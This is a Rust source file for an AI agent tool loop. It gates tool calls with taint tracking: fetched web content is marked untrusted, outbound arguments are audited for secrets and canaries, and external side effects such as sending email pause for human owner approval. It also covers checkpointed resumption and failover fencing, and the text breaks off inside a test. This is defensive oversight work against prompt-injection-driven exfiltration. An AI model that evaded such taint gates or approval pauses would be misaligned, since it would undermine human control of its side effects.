//! Universal single-turn & multi-step tool loop (`AgentLoopRunner`).
//!
//! Written **once** over [`martin_ai::ChatModel`] / [`martin_ai::ModelRouter`], eliminating
//! per-provider tool-loop duplication while enforcing:
//! - Capability-gated tool execution ([`martin_kernel::ScopeCap`]);
//! - Zero-Friction CaMeL taint lattice + pre-committed [`martin_kernel::SinkEnvelope`] gating with
//!   pausable/resumable [`LoopExit::PendingApproval`] checkpoints and paired `tool_call_id` batch integrity;
//! - Pessimistic side-effect failover fencing (never replaying from step 0 on a backup model once
//!   a mutating tool has committed);
//! - Mid-run [`RunController::take_steering`] interrupts (emitting synthetic skipped `ToolResult`
//!   blocks so OpenAI/Anthropic `tool_call_id` pairing stays valid) and `follow_up` continuations;
//! - Fine-grained [`AgentEvent`] lifecycle emission (including live streaming deltas).

use crate::control::RunController;
use crate::event::{AgentEvent, EventBus};
use async_trait::async_trait;
use futures_util::StreamExt;
use martin_ai::{
    AiError, CapabilityRole, ChatModel, ChatRequest, ChatResponse, ContentBlock, MediaSource,
    ModelMessage, ModelRouter, ModelUsage, StreamEvent, ToolChoice, ToolDefinition, collect_stream,
};
use martin_kernel::{
    CamelGateDecision, ScopeCap, SinkEnvelope, TaintFlags, ToolCallClassification,
    evaluate_camel_gate,
};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::sync::Arc;
use std::time::Instant;
use tokio_util::sync::CancellationToken;
use uuid::Uuid;

/// Provenance, System 0 capability context, and live CaMeL taint state passed to every tool execution.
#[derive(Debug, Clone)]
pub struct AgentToolContext {
    pub scope_cap: ScopeCap,
    pub channel_id: String,
    pub trigger_event_id: String,
    pub source_event_ids: Vec<String>,
    pub requester_id: String,
    /// Monotone CaMeL taint flags accumulated before and during this execution.
    pub taint: TaintFlags,
    /// Immutable pre-committed SinkEnvelope extracted before step 1 from clean Owner input/config.
    pub sink_envelope: SinkEnvelope,
}

/// One unexecuted tool call preserved inside a paused [`LoopCheckpoint`].
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PendingToolCall {
    pub call_id: String,
    pub tool_name: String,
    pub arguments: serde_json::Value,
}

/// Lean, base64-stripped serializable checkpoint stored in `pending_approvals.checkpoint_json`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LoopCheckpoint {
    pub messages: Vec<ModelMessage>,
    pub paused_call: PendingToolCall,
    pub remaining_tool_calls: Vec<PendingToolCall>,
    pub classification: ToolCallClassification,
    pub taint: TaintFlags,
    pub sink_envelope: SinkEnvelope,
    pub steps_used: usize,
    pub tools_called: Vec<String>,
}

/// Details returned when [`AgentLoopRunner`] deterministically halts before an unapproved external side effect.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PendingApprovalPause {
    pub reason: String,
    pub canonical_binding_sha256: String,
    pub checkpoint: LoopCheckpoint,
}

/// Terminal or paused exit state of [`AgentLoopRunner::run`].
#[derive(Debug, Clone)]
pub enum LoopExit {
    Completed,
    PendingApproval(Box<PendingApprovalPause>),
}

/// Decision applied to `checkpoint.paused_call` when resuming from a saved [`LoopCheckpoint`].
#[derive(Debug, Clone)]
pub enum ApprovalResumeDecision {
    /// Owner approved and System 0 executed the verified tool call after TOCTOU/recall checks.
    Approved { content: String, is_error: bool },
    /// Owner rejected (or policy aborted) the paused call; remaining calls in the same batch receive
    /// paired synthetic error `ToolResult` blocks so provider APIs never return HTTP 400.
    Rejected { reason: String },
}

/// Resume payload injected into [`AgentLoopRequest::resume_state`] to continue from a paused batch.
#[derive(Debug, Clone)]
pub struct LoopResumeState {
    pub checkpoint: LoopCheckpoint,
    pub decision: ApprovalResumeDecision,
}

/// System-0-sandboxed tool executor invoked by [`AgentLoopRunner`].
#[async_trait]
pub trait AgentToolExecutor: Send + Sync {
    fn definitions(&self, scope_cap: &ScopeCap) -> Vec<ToolDefinition>;

    /// Dynamically classifies a tool call *before* execution (expanding meta-tools like `mcp_invoke`
    /// against pinned MCP mutability/schema metadata).
    fn classify_call(
        &self,
        tool_name: &str,
        arguments: &serde_json::Value,
        _ctx: &AgentToolContext,
    ) -> ToolCallClassification {
        ToolCallClassification::read_only(tool_name, arguments.clone(), TaintFlags::CLEAN)
    }

    /// Runs outbound canary/secret/PII auditing over `ExternalSideEffect` arguments before allowing
    /// autonomous execution under CaMeL. Returning `Err(reason)` forces HITL approval.
    fn audit_external_args(
        &self,
        _classification: &ToolCallClassification,
        _ctx: &AgentToolContext,
    ) -> Result<(), String> {
        Ok(())
    }

    /// Optional post-execution taint refinement inspected from tool output (e.g. `memory_recall`
    /// returning events/facts originated by non-Owner or webhook -> `TaintFlags::UNTRUSTED_MEMORY`).
    fn extra_observation_taint(&self, _tool_name: &str, _output: &str) -> TaintFlags {
        TaintFlags::CLEAN
    }

    async fn execute(
        &self,
        tool_name: &str,
        arguments: serde_json::Value,
        ctx: &AgentToolContext,
        cancel: CancellationToken,
    ) -> Result<String, String>;

    /// Returns `true` once any mutating tool has committed or been pessimistically dispatched.
    fn has_committed_side_effects(&self) -> bool {
        false
    }

    /// Human-readable receipts of committed side effects so callers never ghost the user if a
    /// subsequent synthesis step fails.
    fn committed_receipts(&self) -> Vec<String> {
        Vec::new()
    }
}

/// Request parameters for [`AgentLoopRunner`].
#[derive(Clone)]
pub struct AgentLoopRequest {
    pub run_id: String,
    pub role: CapabilityRole,
    pub tool_ctx: AgentToolContext,
    pub initial_messages: Vec<ModelMessage>,
    pub max_steps: usize,
    pub max_tokens: u32,
    pub temperature: Option<f64>,
    pub stream_deltas: bool,
    pub executor: Option<Arc<dyn AgentToolExecutor>>,
    pub controller: RunController,
    /// Optional saved checkpoint + Owner decision to resume a paused approval run cleanly.
    pub resume_state: Option<LoopResumeState>,
}

impl AgentLoopRequest {
    pub fn new(
        role: CapabilityRole,
        tool_ctx: AgentToolContext,
        initial_messages: Vec<ModelMessage>,
        max_tokens: u32,
    ) -> Self {
        Self {
            run_id: Uuid::new_v4().to_string(),
            role,
            tool_ctx,
            initial_messages,
            max_steps: 1,
            max_tokens,
            temperature: None,
            stream_deltas: false,
            executor: None,
            controller: RunController::default(),
            resume_state: None,
        }
    }

    pub fn with_tools(mut self, executor: Arc<dyn AgentToolExecutor>, max_steps: usize) -> Self {
        self.executor = Some(executor);
        self.max_steps = max_steps.max(1);
        self
    }

    pub fn with_controller(mut self, controller: RunController) -> Self {
        self.controller = controller;
        self
    }

    pub fn with_streaming(mut self, enabled: bool) -> Self {
        self.stream_deltas = enabled;
        self
    }

    pub fn with_resume_state(mut self, resume: LoopResumeState) -> Self {
        self.resume_state = Some(resume);
        self
    }
}

/// Output produced by a completed or paused [`AgentLoopRunner`] run.
#[derive(Debug, Clone)]
pub struct AgentLoopOutput {
    pub run_id: String,
    pub text: String,
    pub messages: Vec<ModelMessage>,
    pub steps_used: usize,
    pub tools_called: Vec<String>,
    pub usage: ModelUsage,
    pub final_taint: TaintFlags,
    pub exit: LoopExit,
}

/// Strips inline base64 image payloads from `ModelMessage` slices so SQLite `checkpoint_json`
/// stays lean (replacing them with deterministic compact hash references).
pub fn strip_inline_base64_from_messages(messages: &[ModelMessage]) -> Vec<ModelMessage> {
    messages
        .iter()
        .map(|msg| match msg {
            ModelMessage::System { blocks } => ModelMessage::System {
                blocks: blocks.clone(),
            },
            ModelMessage::User { content } => ModelMessage::User {
                content: content.iter().map(strip_block_base64).collect(),
            },
            ModelMessage::Assistant { content } => ModelMessage::Assistant {
                content: content.iter().map(strip_block_base64).collect(),
            },
            ModelMessage::ToolResult {
                tool_call_id,
                tool_name,
                content,
                is_error,
                cache_control,
            } => ModelMessage::ToolResult {
                tool_call_id: tool_call_id.clone(),
                tool_name: tool_name.clone(),
                content: strip_inline_data_uris(content),
                is_error: *is_error,
                cache_control: *cache_control,
            },
        })
        .collect()
}

fn strip_block_base64(block: &ContentBlock) -> ContentBlock {
    match block {
        ContentBlock::Image {
            source: MediaSource::Base64 { media_type, data },
            cache_control,
        } => {
            let mut hasher = Sha256::new();
            hasher.update(data.as_bytes());
            let hash_prefix = &hex::encode(hasher.finalize())[..16];
            ContentBlock::Text {
                text: format!("[stripped_media_ref:{media_type}:sha256:{hash_prefix}]"),
                cache_control: *cache_control,
            }
        }
        ContentBlock::Image {
            source: MediaSource::Url { url },
            cache_control,
        } if url.starts_with("data:") => {
            let mut hasher = Sha256::new();
            hasher.update(url.as_bytes());
            let hash_prefix = &hex::encode(hasher.finalize())[..16];
            ContentBlock::Text {
                text: format!("[stripped_media_ref:data_uri:sha256:{hash_prefix}]"),
                cache_control: *cache_control,
            }
        }
        ContentBlock::Text {
            text,
            cache_control,
        } => ContentBlock::Text {
            text: strip_inline_data_uris(text),
            cache_control: *cache_control,
        },
        other => other.clone(),
    }
}

fn strip_inline_data_uris(raw: &str) -> String {
    if !raw.contains("data:image/") && !raw.contains("data:audio/") {
        return raw.to_string();
    }
    let mut out = String::with_capacity(raw.len().min(4096));
    let mut rest = raw;
    while let Some(idx) = rest.find("data:") {
        out.push_str(&rest[..idx]);
        let tail = &rest[idx..];
        let is_media_b64 = (tail.starts_with("data:image/") || tail.starts_with("data:audio/"))
            && tail.contains(";base64,");
        if !is_media_b64 {
            out.push_str("data:");
            rest = &tail[5..];
            continue;
        }
        let end = tail
            .find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | ')' | '>' | ']' | '}'))
            .unwrap_or(tail.len());
        let uri = &tail[..end];
        let mut hasher = Sha256::new();
        hasher.update(uri.as_bytes());
        let hash_prefix = &hex::encode(hasher.finalize())[..16];
        out.push_str(&format!("[stripped_media_ref:sha256:{hash_prefix}]"));
        rest = &tail[end..];
    }
    out.push_str(rest);
    out
}

enum BatchOutcome {
    Continue,
    Paused(Box<PendingApprovalPause>),
}

/// Universal agent execution loop running over [`ModelRouter`] and [`EventBus`].
#[derive(Clone)]
pub struct AgentLoopRunner {
    router: ModelRouter,
    events: EventBus,
}

impl AgentLoopRunner {
    pub fn new(router: ModelRouter, events: EventBus) -> Self {
        Self { router, events }
    }

    pub fn from_model(model: Arc<dyn ChatModel>, events: EventBus) -> Self {
        Self {
            router: ModelRouter::uniform("default", model),
            events,
        }
    }

    pub fn event_bus(&self) -> &EventBus {
        &self.events
    }

    pub fn router(&self) -> &ModelRouter {
        &self.router
    }

    /// Executes the agent loop across model candidates with side-effect-safe failover.
    pub async fn run(&self, req: AgentLoopRequest) -> Result<AgentLoopOutput, AiError> {
        let candidates = self.router.candidates_for(req.role);
        if candidates.is_empty() {
            return Err(AiError::Provider {
                provider: "router".to_string(),
                status: None,
                message: format!("no model configured for role `{}`", req.role.as_str()),
            });
        }

        let scope = req.tool_ctx.scope_cap.scope().clone();
        self.events.emit(AgentEvent::RunStart {
            run_id: req.run_id.clone(),
            scope: scope.clone(),
        });

        let mut last_err = None;
        for entry in candidates {
            let max_tokens = match entry.max_output_tokens {
                Some(cap) => req.max_tokens.min(cap),
                None => req.max_tokens,
            };
            let max_steps = match entry.max_tool_steps {
                Some(cap) => req.max_steps.min(cap).max(1),
                None => req.max_steps.max(1),
            };

            match self
                .run_with_single_model(entry.model.as_ref(), &req, max_tokens, max_steps)
                .await
            {
                Ok(out) => {
                    self.events.emit(AgentEvent::RunEnd {
                        run_id: req.run_id,
                        scope,
                        steps: out.steps_used,
                        usage: out.usage,
                        cancelled: false,
                    });
                    return Ok(out);
                }
                Err(AiError::Cancelled) => {
                    self.events.emit(AgentEvent::RunEnd {
                        run_id: req.run_id,
                        scope,
                        steps: 0,
                        usage: ModelUsage::default(),
                        cancelled: true,
                    });
                    return Err(AiError::Cancelled);
                }
                Err(err) => {
                    let committed = req
                        .executor
                        .as_ref()
                        .is_some_and(|ex| ex.has_committed_side_effects());
                    if committed || !err.is_retriable() {
                        if committed {
                            tracing::warn!(
                                run_id = %req.run_id,
                                profile = %entry.profile_id,
                                error = %err,
                                "refusing tool-loop failover after committed side effects"
                            );
                        }
                        self.events.emit(AgentEvent::RunEnd {
                            run_id: req.run_id,
                            scope,
                            steps: 0,
                            usage: ModelUsage::default(),
                            cancelled: false,
                        });
                        return Err(err);
                    }
                    tracing::warn!(
                        run_id = %req.run_id,
                        profile = %entry.profile_id,
                        error = %err,
                        "agent loop failed prior to side effects; failing over to next candidate"
                    );
                    last_err = Some(err);
                }
            }
        }

        self.events.emit(AgentEvent::RunEnd {
            run_id: req.run_id,
            scope,
            steps: 0,
            usage: ModelUsage::default(),
            cancelled: false,
        });
        Err(last_err.unwrap())
    }

    async fn run_with_single_model(
        &self,
        model: &dyn ChatModel,
        req: &AgentLoopRequest,
        max_tokens: u32,
        max_steps: usize,
    ) -> Result<AgentLoopOutput, AiError> {
        let cancel = req.controller.cancellation_token();
        let tool_defs = match &req.executor {
            Some(ex) => ex.definitions(&req.tool_ctx.scope_cap),
            None => Vec::new(),
        };

        let mut total_usage = ModelUsage::default();
        let mut last_text = String::new();
        let mut live_ctx = req.tool_ctx.clone();

        let (mut messages, mut steps_used, mut tools_called, pending_resume_batch) =
            if let Some(ref resume) = req.resume_state {
                let cp = &resume.checkpoint;
                live_ctx.taint = live_ctx.taint.union(cp.taint);
                live_ctx.sink_envelope = cp.sink_envelope.clone();
                let mut msgs = cp.messages.clone();
                let mut called = cp.tools_called.clone();
                called.push(cp.paused_call.tool_name.clone());

                match &resume.decision {
                    ApprovalResumeDecision::Approved { content, is_error } => {
                        if !*is_error {
                            live_ctx.taint |= cp.classification.observation_taint;
                            if let Some(ex) = req.executor.as_ref() {
                                live_ctx.taint |=
                                    ex.extra_observation_taint(&cp.paused_call.tool_name, content);
                            }
                        }
                        msgs.push(ModelMessage::tool_result(
                            cp.paused_call.call_id.clone(),
                            cp.paused_call.tool_name.clone(),
                            content.clone(),
                            *is_error,
                        ));
                        (
                            msgs,
                            cp.steps_used,
                            called,
                            Some(cp.remaining_tool_calls.clone()),
                        )
                    }
                    ApprovalResumeDecision::Rejected { reason } => {
                        msgs.push(ModelMessage::tool_result(
                            cp.paused_call.call_id.clone(),
                            cp.paused_call.tool_name.clone(),
                            format!("tool_error: rejected by owner approval gate ({reason})"),
                            true,
                        ));
                        // Preserve strict OpenAI/Anthropic `tool_call_id` pairing for every
                        // remaining unexecuted tool call in the paused assistant turn!
                        for rem in &cp.remaining_tool_calls {
                            msgs.push(ModelMessage::tool_result(
                                rem.call_id.clone(),
                                rem.tool_name.clone(),
                                "[tool skipped after owner rejected preceding approval in batch]",
                                true,
                            ));
                        }
                        (msgs, cp.steps_used, called, None)
                    }
                }
            } else {
                (req.initial_messages.clone(), 0usize, Vec::new(), None)
            };

        let approx_chars: usize = messages
            .iter()
            .map(|m| serde_json::to_string(m).map(|s| s.len()).unwrap_or(0))
            .sum();
        self.events.emit(AgentEvent::ContextBuilt {
            run_id: req.run_id.clone(),
            message_count: messages.len(),
            approx_chars,
        });

        // Finish any remaining tool calls from an approved mid-batch pause before the next LLM turn!
        if let Some(rem_batch) = pending_resume_batch
            && !rem_batch.is_empty()
            && let Some(executor) = req.executor.as_ref()
            && let BatchOutcome::Paused(pause) = self
                .execute_tool_batch(
                    executor.as_ref(),
                    req,
                    &mut live_ctx,
                    &mut messages,
                    &mut tools_called,
                    steps_used,
                    rem_batch,
                    &cancel,
                )
                .await?
        {
            return Ok(AgentLoopOutput {
                run_id: req.run_id.clone(),
                text: last_text,
                messages,
                steps_used,
                tools_called,
                usage: total_usage,
                final_taint: live_ctx.taint,
                exit: LoopExit::PendingApproval(pause),
            });
        }

        // Ensure resumed runs always get at least 1 synthesis step after the approved/rejected tool!
        let effective_max_steps = max_steps.max(steps_used + 1);

        while steps_used < effective_max_steps {
            if cancel.is_cancelled() {
                return Err(AiError::Cancelled);
            }
            steps_used += 1;
            let is_final_step = steps_used == effective_max_steps;
            self.events.emit(AgentEvent::TurnStart {
                run_id: req.run_id.clone(),
                step: steps_used,
                role: req.role,
                model: model.model_id().to_string(),
            });

            // Keep `tools` declared on the final synthesis step whenever prior turns invoked tools
            // (required by Anthropic and strict OpenAI/vLLM servers), disabling further tool calls
            // via `ToolChoice::None`.
            let (step_tools, step_tool_choice) = if tool_defs.is_empty() {
                (Vec::new(), ToolChoice::Auto)
            } else if !is_final_step {
                (tool_defs.clone(), ToolChoice::Auto)
            } else if !tools_called.is_empty() {
                (tool_defs.clone(), ToolChoice::None)
            } else {
                (Vec::new(), ToolChoice::Auto)
            };

            let mut step_messages = messages.clone();
            if is_final_step && !tools_called.is_empty() {
                step_messages.push(ModelMessage::user_text(
                    "[system] Tool step budget reached. Do NOT call any more tools; synthesize your final answer now strictly from the tool results already observed above.",
                ));
            }

            let chat_req = ChatRequest {
                messages: step_messages,
                tools: step_tools,
                tool_choice: step_tool_choice,
                max_tokens,
                temperature: req.temperature,
                cancel: cancel.clone(),
            };

            let resp = self
                .invoke_model_turn(model, chat_req, &req.run_id, steps_used, req.stream_deltas)
                .await?;
            total_usage.accumulate(resp.usage);
            self.events.emit(AgentEvent::TurnEnd {
                run_id: req.run_id.clone(),
                step: steps_used,
                usage: resp.usage,
            });

            let step_text = resp.text();
            if !step_text.trim().is_empty() {
                last_text = step_text;
            }

            let requested_tools: Vec<PendingToolCall> = resp
                .tool_calls()
                .into_iter()
                .map(|(id, name, args)| PendingToolCall {
                    call_id: id.to_string(),
                    tool_name: name.to_string(),
                    arguments: args.clone(),
                })
                .collect();

            messages.push(ModelMessage::Assistant {
                content: resp.content.clone(),
            });

            if is_final_step || requested_tools.is_empty() || req.executor.is_none() {
                // Before exiting, check if any `follow_up` messages arrived during generation!
                let follow_ups = req.controller.take_follow_ups();
                if !is_final_step && !follow_ups.is_empty() {
                    self.events.emit(AgentEvent::FollowUpQueued {
                        run_id: req.run_id.clone(),
                        count: follow_ups.len(),
                    });
                    messages.extend(follow_ups);
                    continue;
                }

                // Deterministic tool-free recovery: some OpenAI-compatible gateways/models still
                // emit a tool_call or empty content on `tool_choice: "none"` when hitting the final
                // step budget. Flatten tool observations into plain text and make ONE tool-free
                // synthesis call so the worker never folds an empty conclusion.
                if last_text.trim().is_empty() && !tools_called.is_empty() && !cancel.is_cancelled()
                {
                    let synth_step = steps_used + 1;
                    let synth_messages = flatten_messages_for_toolless_synthesis(&messages);
                    self.events.emit(AgentEvent::TurnStart {
                        run_id: req.run_id.clone(),
                        step: synth_step,
                        role: req.role,
                        model: model.model_id().to_string(),
                    });
                    if let Ok(synth_resp) = self
                        .invoke_model_turn(
                            model,
                            ChatRequest {
                                messages: synth_messages,
                                tools: Vec::new(),
                                tool_choice: ToolChoice::Auto,
                                max_tokens: max_tokens.max(512),
                                temperature: req.temperature,
                                cancel: cancel.clone(),
                            },
                            &req.run_id,
                            synth_step,
                            req.stream_deltas,
                        )
                        .await
                    {
                        steps_used = synth_step;
                        total_usage.accumulate(synth_resp.usage);
                        self.events.emit(AgentEvent::TurnEnd {
                            run_id: req.run_id.clone(),
                            step: synth_step,
                            usage: synth_resp.usage,
                        });
                        let synth_text = synth_resp.text();
                        if !synth_text.trim().is_empty() {
                            last_text = synth_text;
                            messages.push(ModelMessage::assistant_text(last_text.clone()));
                        }
                    }
                }

                return Ok(AgentLoopOutput {
                    run_id: req.run_id.clone(),
                    text: last_text,
                    messages,
                    steps_used,
                    tools_called,
                    usage: total_usage,
                    final_taint: live_ctx.taint,
                    exit: LoopExit::Completed,
                });
            }

            let executor = req.executor.as_ref().unwrap();
            if let BatchOutcome::Paused(pause) = self
                .execute_tool_batch(
                    executor.as_ref(),
                    req,
                    &mut live_ctx,
                    &mut messages,
                    &mut tools_called,
                    steps_used,
                    requested_tools,
                    &cancel,
                )
                .await?
            {
                return Ok(AgentLoopOutput {
                    run_id: req.run_id.clone(),
                    text: last_text,
                    messages,
                    steps_used,
                    tools_called,
                    usage: total_usage,
                    final_taint: live_ctx.taint,
                    exit: LoopExit::PendingApproval(pause),
                });
            }
        }

        Ok(AgentLoopOutput {
            run_id: req.run_id.clone(),
            text: last_text,
            messages,
            steps_used,
            tools_called,
            usage: total_usage,
            final_taint: live_ctx.taint,
            exit: LoopExit::Completed,
        })
    }

    #[allow(clippy::too_many_arguments)]
    async fn execute_tool_batch(
        &self,
        executor: &dyn AgentToolExecutor,
        req: &AgentLoopRequest,
        live_ctx: &mut AgentToolContext,
        messages: &mut Vec<ModelMessage>,
        tools_called: &mut Vec<String>,
        steps_used: usize,
        batch: Vec<PendingToolCall>,
        cancel: &CancellationToken,
    ) -> Result<BatchOutcome, AiError> {
        let total_in_batch = batch.len();
        let mut steered_msgs: Vec<ModelMessage> = Vec::new();
        let mut iter = batch.into_iter().enumerate();

        while let Some((idx, call)) = iter.next() {
            if cancel.is_cancelled() {
                return Err(AiError::Cancelled);
            }

            if !steered_msgs.is_empty() {
                // Preserve strict OpenAI/Anthropic `tool_call_id` pairing for skipped tools!
                messages.push(ModelMessage::tool_result(
                    call.call_id,
                    call.tool_name,
                    "[tool skipped due to mid-run user steering]",
                    true,
                ));
                continue;
            }

            if !call.arguments.is_object() {
                let msg = call
                    .arguments
                    .as_str()
                    .unwrap_or("malformed tool arguments (expected JSON object)")
                    .to_string();
                tools_called.push(call.tool_name.clone());
                messages.push(ModelMessage::tool_result(
                    call.call_id,
                    call.tool_name,
                    format!("tool_error: {msg}"),
                    true,
                ));
                continue;
            }

            // Dynamic CaMeL classification + outbound secret/canary/PII audit BEFORE execution!
            let classification = executor.classify_call(&call.tool_name, &call.arguments, live_ctx);
            let outbound_audit_ok = executor
                .audit_external_args(&classification, live_ctx)
                .is_ok();
            if let CamelGateDecision::RequireApproval { reason } = evaluate_camel_gate(
                live_ctx.taint,
                &classification,
                &live_ctx.sink_envelope,
                outbound_audit_ok,
            ) {
                let remaining_tool_calls: Vec<PendingToolCall> = iter.map(|(_, rem)| rem).collect();
                let canonical_binding_sha256 = classification.canonical_binding_sha256();
                let stripped_msgs = strip_inline_base64_from_messages(messages);

                self.events.emit(AgentEvent::ApprovalRequired {
                    run_id: req.run_id.clone(),
                    scope: live_ctx.scope_cap.scope().clone(),
                    tool_name: classification.canonical_tool_id.clone(),
                    taint_flags: live_ctx.taint.bits(),
                    reason: reason.clone(),
                });

                return Ok(BatchOutcome::Paused(Box::new(PendingApprovalPause {
                    reason,
                    canonical_binding_sha256,
                    checkpoint: LoopCheckpoint {
                        messages: stripped_msgs,
                        paused_call: call,
                        remaining_tool_calls,
                        classification,
                        taint: live_ctx.taint,
                        sink_envelope: live_ctx.sink_envelope.clone(),
                        steps_used,
                        tools_called: tools_called.clone(),
                    },
                })));
            }

            self.events.emit(AgentEvent::ToolExecutionStart {
                run_id: req.run_id.clone(),
                step: steps_used,
                call_id: call.call_id.clone(),
                tool_name: call.tool_name.clone(),
            });
            tools_called.push(call.tool_name.clone());

            let started = Instant::now();
            let exec_res = executor
                .execute(&call.tool_name, call.arguments, live_ctx, cancel.clone())
                .await;
            let duration_ms = started.elapsed().as_millis() as u64;

            let (content, is_error) = match exec_res {
                Ok(out) => {
                    // Monotone CaMeL taint propagation once untrusted observation enters context!
                    live_ctx.taint |= classification.observation_taint;
                    live_ctx.taint |= executor.extra_observation_taint(&call.tool_name, &out);
                    (out, false)
                }
                Err(err) => (format!("tool_error: {err}"), true),
            };

            self.events.emit(AgentEvent::ToolExecutionEnd {
                run_id: req.run_id.clone(),
                step: steps_used,
                call_id: call.call_id.clone(),
                tool_name: call.tool_name.clone(),
                is_error,
                duration_ms,
            });

            messages.push(ModelMessage::tool_result(
                call.call_id,
                call.tool_name,
                content,
                is_error,
            ));

            // Poll mid-run `steer()` after each completed tool execution!
            let newly_steered = req.controller.take_steering();
            if !newly_steered.is_empty() {
                let skipped = total_in_batch.saturating_sub(idx + 1);
                self.events.emit(AgentEvent::Steered {
                    run_id: req.run_id.clone(),
                    skipped_tools: skipped,
                });
                steered_msgs.extend(newly_steered);
            }
        }

        if !steered_msgs.is_empty() {
            messages.extend(steered_msgs);
        }
        Ok(BatchOutcome::Continue)
    }

    async fn invoke_model_turn(
        &self,
        model: &dyn ChatModel,
        chat_req: ChatRequest,
        run_id: &str,
        step: usize,
        stream_deltas: bool,
    ) -> Result<ChatResponse, AiError> {
        if !stream_deltas {
            return model.complete(chat_req).await;
        }

        let raw_stream = model.stream(chat_req).await?;
        let bus = self.events.clone();
        let run_id_owned = run_id.to_string();
        let tapped = raw_stream.inspect(move |item| {
            if let Ok(ev) = item {
                match ev {
                    StreamEvent::TextDelta(d) => bus.emit(AgentEvent::MessageDelta {
                        run_id: run_id_owned.clone(),
                        step,
                        delta: d.clone(),
                    }),
                    StreamEvent::ThinkingDelta(d) => bus.emit(AgentEvent::ThinkingDelta {
                        run_id: run_id_owned.clone(),
                        step,
                        delta: d.clone(),
                    }),
                    _ => {}
                }
            }
        });
        collect_stream(Box::pin(tapped)).await
    }
}

/// Flattens a tool-bearing conversation history into provider-agnostic System + single User
/// plain-text transcript so a final tool-free synthesis call never trips strict Anthropic/vLLM
/// tool-block schema validators.
fn flatten_messages_for_toolless_synthesis(messages: &[ModelMessage]) -> Vec<ModelMessage> {
    const MAX_RESULT_CHARS: usize = 3_000;
    const MAX_TOTAL_CHARS: usize = 14_000;

    let mut out = Vec::new();
    let mut parts = Vec::new();
    let mut used_chars = 0usize;

    let mut push_part = |part: String| {
        if used_chars >= MAX_TOTAL_CHARS || part.is_empty() {
            return;
        }
        let remain = MAX_TOTAL_CHARS - used_chars;
        let clipped: String = part.chars().take(remain).collect();
        used_chars += clipped.chars().count();
        parts.push(clipped);
    };

    for msg in messages {
        match msg {
            ModelMessage::System { blocks } => {
                out.push(ModelMessage::System {
                    blocks: blocks.clone(),
                });
            }
            ModelMessage::User { content } => {
                let text: String = content
                    .iter()
                    .filter_map(|b| match b {
                        ContentBlock::Text { text, .. } => Some(text.as_str()),
                        _ => None,
                    })
                    .collect::<Vec<_>>()
                    .join("\n");
                if !text.trim().is_empty() {
                    push_part(format!("[request]\n{}", text.trim()));
                }
            }
            ModelMessage::Assistant { content } => {
                let text: String = content
                    .iter()
                    .filter_map(|b| match b {
                        ContentBlock::Text { text, .. } => Some(text.as_str()),
                        _ => None,
                    })
                    .collect::<Vec<_>>()
                    .join("\n");
                if !text.trim().is_empty() {
                    push_part(format!("[assistant_note]\n{}", text.trim()));
                }
            }
            ModelMessage::ToolResult {
                tool_name,
                content,
                is_error,
                ..
            } => {
                let clipped: String = content.trim().chars().take(MAX_RESULT_CHARS).collect();
                let status = if *is_error { "error" } else { "ok" };
                push_part(format!(
                    "<tool_result tool=\"{tool_name}\" status=\"{status}\">\n{clipped}\n</tool_result>"
                ));
            }
        }
    }

    parts.push(
        "[system] Tool calls are now disabled. Synthesize your final answer strictly from the tool results above (following the required output format in the system prompt).".to_string(),
    );
    out.push(ModelMessage::user_text(parts.join("\n\n")));
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use martin_ai::MockChatModel;
    use martin_kernel::{
        ActiveScope, ScopeAuthority, ToolEffectClass, TrustTier, extract_destination_sinks,
    };
    use std::sync::atomic::{AtomicBool, Ordering};

    struct TestTools {
        handle_for_steer: Option<crate::RunHandle>,
        mutated: AtomicBool,
    }

    #[async_trait]
    impl AgentToolExecutor for TestTools {
        fn definitions(&self, _scope_cap: &ScopeCap) -> Vec<ToolDefinition> {
            vec![
                ToolDefinition::new(
                    "lookup",
                    "test lookup",
                    serde_json::json!({"type": "object"}),
                ),
                ToolDefinition::new(
                    "web_fetch",
                    "fetch web",
                    serde_json::json!({"type": "object"}),
                ),
                ToolDefinition::new(
                    "send_email",
                    "send email",
                    serde_json::json!({"type": "object"}),
                ),
            ]
        }

        fn classify_call(
            &self,
            tool_name: &str,
            arguments: &serde_json::Value,
            _ctx: &AgentToolContext,
        ) -> ToolCallClassification {
            match tool_name {
                "web_fetch" => ToolCallClassification::read_only(
                    "web_fetch",
                    arguments.clone(),
                    TaintFlags::UNTRUSTED_WEB,
                ),
                "send_email" => ToolCallClassification {
                    canonical_tool_id: "send_email".into(),
                    canonical_args: arguments.clone(),
                    mcp_schema_sha256: None,
                    effect_class: ToolEffectClass::ExternalSideEffect,
                    observation_taint: TaintFlags::CLEAN,
                    always_require_approval: false,
                    destination_sinks: extract_destination_sinks(arguments),
                },
                _ => ToolCallClassification::read_only(
                    tool_name,
                    arguments.clone(),
                    TaintFlags::CLEAN,
                ),
            }
        }

        async fn execute(
            &self,
            tool_name: &str,
            _arguments: serde_json::Value,
            _ctx: &AgentToolContext,
            _cancel: CancellationToken,
        ) -> Result<String, String> {
            if tool_name == "mutate" || tool_name == "send_email" {
                self.mutated.store(true, Ordering::SeqCst);
            }
            if let Some(ref h) = self.handle_for_steer {
                h.steer(ModelMessage::user_text("actually switch topic!"));
            }
            Ok(format!("ok:{tool_name}"))
        }

        fn has_committed_side_effects(&self) -> bool {
            self.mutated.load(Ordering::SeqCst)
        }
    }

    fn sample_tool_ctx() -> AgentToolContext {
        let auth = ScopeAuthority::default();
        let scope = ActiveScope::private("telegram", "u1").unwrap();
        AgentToolContext {
            scope_cap: auth.authorize(scope, "u1", TrustTier::Member),
            channel_id: "u1".to_string(),
            trigger_event_id: "ev1".to_string(),
            source_event_ids: vec!["ev1".to_string()],
            requester_id: "u1".to_string(),
            taint: TaintFlags::CLEAN,
            sink_envelope: SinkEnvelope::empty(),
        }
    }

    #[tokio::test]
    async fn steer_skips_remaining_tools_with_valid_pairing_and_emits_events() {
        let first_turn = ChatResponse {
            content: vec![
                ContentBlock::tool_call("c1", "lookup", serde_json::json!({})),
                ContentBlock::tool_call("c2", "lookup", serde_json::json!({})),
            ],
            stop_reason: martin_ai::StopReason::ToolUse,
            usage: ModelUsage::default(),
            model: "mock".to_string(),
        };
        let second_turn = ChatResponse::from_text("mock", "Steered reply!");
        let model = Arc::new(MockChatModel::from_responses(
            "mock",
